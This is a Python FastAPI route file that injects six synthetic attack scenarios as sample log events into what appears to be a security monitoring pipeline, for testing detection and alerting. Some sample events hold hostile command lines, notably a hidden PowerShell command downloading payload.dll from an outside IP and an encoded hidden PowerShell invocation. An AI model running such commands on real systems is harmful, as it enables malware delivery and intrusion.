import json
from fastapi import APIRouter, Depends, HTTPException
from sqlalchemy.orm import Session
from typing import Dict, Any, List
from datetime import datetime, timedelta
import time
from backend.core.database import get_db
from backend.pipeline.parser import ingest_file

router = APIRouter()

# SCENARIOS DICT
SCENARIOS = {
    "1": """[
        {"timestamp": "2026-09-21T10:00:00Z", "event_type": "auth_fail", "username": "administrator", "hostname": "WIN-SRV-01", "source_ip": "10.0.0.150", "event_id": "4625"},
        {"timestamp": "2026-09-21T10:01:00Z", "event_type": "auth_fail", "username": "administrator", "hostname": "WIN-SRV-01", "source_ip": "10.0.0.150", "event_id": "4625"},
        {"timestamp": "2026-09-21T10:01:30Z", "event_type": "auth_fail", "username": "administrator", "hostname": "WIN-SRV-01", "source_ip": "10.0.0.150", "event_id": "4625"},
        {"timestamp": "2026-09-21T10:02:10Z", "event_type": "auth_fail", "username": "administrator", "hostname": "WIN-SRV-01", "source_ip": "10.0.0.150", "event_id": "4625"},
        {"timestamp": "2026-09-21T10:03:00Z", "event_type": "auth_fail", "username": "administrator", "hostname": "WIN-SRV-01", "source_ip": "10.0.0.150", "event_id": "4625"},
        {"timestamp": "2026-09-21T10:04:00Z", "event_type": "auth_success", "username": "administrator", "hostname": "WIN-SRV-01", "source_ip": "10.0.0.150", "event_id": "4624"}
    ]""",
    "2": """[
        {"timestamp": "2026-09-22T14:15:00Z", "event_type": "process_creation", "username": "j.smith", "hostname": "DESKTOP-X19", "process": "powershell.exe", "command_line": "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAiAEgA...", "event_id": "1", "parent_process": "cmd.exe"}
    ]""",
    "3": """[
        {"timestamp": "2026-09-23T08:00:00Z", "event_type": "vpn_login", "username": "m.johnson", "source_ip": "203.0.113.42", "action": "built", "source_country": "United States", "source_state": "NY", "port": 443},
        {"timestamp": "2026-09-23T08:15:00Z", "event_type": "vpn_login", "username": "m.johnson", "source_ip": "185.11.200.5", "action": "built", "source_country": "Russia", "source_state": "Moscow", "port": 443}
    ]""",
    "4": """[
        {"timestamp": "2026-09-24T11:05:00Z", "event_type": "process_creation", "username": "www-data", "hostname": "WEB-SRV-01", "process": "cmd.exe", "command_line": "cmd.exe /c whoami", "event_id": "1", "parent_process": "w3wp.exe"},
        {"timestamp": "2026-09-24T11:05:05Z", "event_type": "process_creation", "username": "www-data", "hostname": "WEB-SRV-01", "process": "net.exe", "command_line": "net user /domain", "event_id": "1", "parent_process": "cmd.exe"},
        {"timestamp": "2026-09-24T11:05:15Z", "event_type": "process_creation", "username": "www-data", "hostname": "WEB-SRV-01", "process": "ping.exe", "command_line": "ping 8.8.8.8 -n 1", "event_id": "1", "parent_process": "cmd.exe"}
    ]""",
    "5": """[
        {"timestamp": "2026-09-25T16:20:00Z", "event_type": "file_creation", "username": "a.baker", "hostname": "WORKSTATION-05", "file_name": "C:\\\\Users\\\\a.baker\\\\Downloads\\\\invoice_urgent.exe", "event_id": "11"},
        {"timestamp": "2026-09-25T16:21:00Z", "event_type": "process_creation", "username": "a.baker", "hostname": "WORKSTATION-05", "process": "invoice_urgent.exe", "command_line": "invoice_urgent.exe", "event_id": "1"},
        {"timestamp": "2026-09-25T16:21:05Z", "event_type": "network_conn", "username": "a.baker", "hostname": "WORKSTATION-05", "source_ip": "10.1.5.22", "destination_ip": "45.33.32.156", "destination_port": "8080", "process": "invoice_urgent.exe", "event_id": "3"}
    ]""",
    "6": """[
        {"timestamp": "2026-09-26T02:00:00Z", "event_type": "auth_fail", "username": "sysadmin", "hostname": "DC-01", "source_ip": "10.0.50.12", "event_id": "4625"},
        {"timestamp": "2026-09-26T02:02:00Z", "event_type": "auth_success", "username": "sysadmin", "hostname": "DC-01", "source_ip": "10.0.50.12", "event_id": "4624"},
        {"timestamp": "2026-09-26T02:05:00Z", "event_type": "process_creation", "username": "sysadmin", "hostname": "DC-01", "process": "powershell.exe", "command_line": "powershell.exe -w hidden -c (New-Object Net.WebClient).DownloadFile('http://185.220.101.44/payload.dll', 'C:\\\\Windows\\\\Temp\\\\payload.dll')", "event_id": "1", "parent_process": "explorer.exe"},
        {"timestamp": "2026-09-26T02:06:00Z", "event_type": "network_conn", "username": "sysadmin", "hostname": "DC-01", "source_ip": "10.0.0.5", "destination_ip": "185.220.101.44", "destination_port": "80", "process": "powershell.exe", "event_id": "3"},
        {"timestamp": "2026-09-26T02:07:00Z", "event_type": "file_creation", "username": "sysadmin", "hostname": "DC-01", "file_name": "C:\\\\Windows\\\\Temp\\\\payload.dll", "event_id": "11"}
    ]"""
}

@router.post("/inject")
async def inject_scenario(payload: Dict[str, str], db: Session = Depends(get_db)):
    scenario_id = str(payload.get("scenario", ""))
    
    # Map letters A and B to 6 and 3 for backward compatibility in tests
    if scenario_id == "A":
        scenario_id = "6"
    elif scenario_id == "B":
        scenario_id = "3"
        
    if scenario_id not in SCENARIOS:
        raise HTTPException(status_code=400, detail="Invalid scenario ID")
        
    content = SCENARIOS[scenario_id]
    source_type = "json"
    
    # We do a direct ingest using original timestamps
    events = json.loads(content)
    content = json.dumps(events)
    
    # We do a direct ingest
    result = ingest_file(content, filename=f"scenario_{scenario_id}.json", source_type=source_type, db=db)
    
    # Broadcast via WebSocket
    from backend.realtime.websocket import manager
    for evt in result.get("events", []):
        # ensure dict mapping for WS
        evt_dict = {
            "id": evt.get("id", ""),
            "timestamp": evt.get("timestamp", ""),
            "event_type": evt.get("event_type", ""),
            "source": evt.get("source", ""),
            "source_ip": evt.get("source_ip", ""),
            "hostname": evt.get("hostname", ""),
            "username": evt.get("username", ""),
            "process": evt.get("process", ""),
            "command_line": evt.get("command_line", ""),
            "raw_event": evt.get("raw_event_id", "")
        }
        await manager.broadcast({"type": "new_event", "data": evt_dict})
        
    for alert in result.get("alerts", []):
        await manager.broadcast({"type": "new_alert", "data": alert})
        
    return {"message": f"Scenario {scenario_id} injected.", "stats": result.get("stats")}
